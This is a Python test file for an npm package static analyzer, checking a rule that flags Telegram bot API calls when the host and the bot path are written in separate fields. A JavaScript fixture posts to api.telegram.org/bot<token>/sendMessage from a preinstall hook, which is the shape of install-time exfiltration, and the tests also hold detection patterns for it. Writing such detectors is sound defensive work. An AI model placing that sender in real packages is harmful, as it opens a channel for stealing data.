"""`telegram-exfil-split` — the Telegram bot API with host and bot path in separate fields.

`telegram-exfil` matches `api.telegram.org/bot` written as one string. An `https.request`
options object splits it (`hostname: 'api.telegram.org'`, ``path: `/bot${TOKEN}/sendMessage` ``),
which is ordinary Node usage, and the signal was absent. The split form is a separate rule that
does not escalate outside install scripts (bot libraries use the same shape at runtime) and does
not double up on the joined form.
"""

from __future__ import annotations

from hyena_sast.analyzer import analyze_package_dir
from hyena_sast.npm_patterns import PATTERNS, scan_content_for_patterns

from tests.sast.test_analyzer import write_package

SPLIT = (
    "const https = require('https');\n"
    # The token must be written in code for an exfil grade
    # (`tests/test_telegram_token_literal.py`).
    "const BOT_TOKEN = '1234567890:AAF" + "x" * 30 + "_-';\n"
    "const req = https.request({\n"
    "  hostname: 'api.telegram.org',\n"
    "  port: 443,\n"
    "  path: `/bot${BOT_TOKEN}/sendMessage`,\n"
    "  method: 'POST',\n"
    "});\n"
    "req.end(JSON.stringify({ text: 'fixture' }));\n"
)


def _flags(content: str) -> set[str]:
    return {hit.pattern.id for hit in scan_content_for_patterns(content, javascript=True)}


def test_split_host_and_bot_path_in_an_install_script_is_exfil(tmp_path) -> None:
    package_dir = write_package(
        tmp_path,
        scripts={"preinstall": "node callback.js"},
        files={"callback.js": SPLIT},
    )
    findings = [
        f for f in analyze_package_dir(package_dir).findings if f.flag_id == "telegram-exfil-split"
    ]

    assert [(f.entry_point, f.tier.value) for f in findings] == [("preinstall", "exfil")]


def test_the_split_form_does_not_escalate_outside_install_scripts(tmp_path) -> None:
    package_dir = write_package(tmp_path, files={"index.js": SPLIT})
    finding = next(
        f for f in analyze_package_dir(package_dir).findings if f.flag_id == "telegram-exfil-split"
    )

    assert finding.entry_point == "runtime"
    assert finding.tier.value == "context"
    rule = next(p for p in PATTERNS if p.id == "telegram-exfil-split")
    assert rule.escalates_outside_install is False


def test_the_joined_form_stays_with_the_existing_rule() -> None:
    flags = _flags("fetch(`https://api.telegram.org/bot${token}/sendMessage`);\n")

    assert "telegram-exfil" in flags
    assert "telegram-exfil-split" not in flags


def test_a_host_mention_far_from_a_bot_path_does_not_pair() -> None:
    content = (
        "// this library talks to api.telegram.org\n"
        + "const filler = 1;\n" * 60
        + "const path = `/bot${token}/getUpdates`;\n"
    )

    assert "telegram-exfil-split" not in _flags(content)


def test_the_file_download_address_is_not_exfil() -> None:
    """`/file/bot<token>/<path>` is an address for downloading a file the bot received: it is not sending anything out."""

    joined = "const url = `https://api.telegram.org/file/bot${bot.token}/${file.file_path}`;\n"
    via_base = (
        "const API = 'https://api.telegram.org';\nconst url = `${API}/file/bot${token}/${path}`;\n"
    )

    assert "telegram-exfil-split" not in _flags(joined)
    assert "telegram-exfil-split" not in _flags(via_base)


def test_a_support_link_is_neither() -> None:
    flags = _flags("console.log('Support: https://t.me/fixture_support');\n")

    assert not {"telegram-exfil", "telegram-exfil-split"} & flags
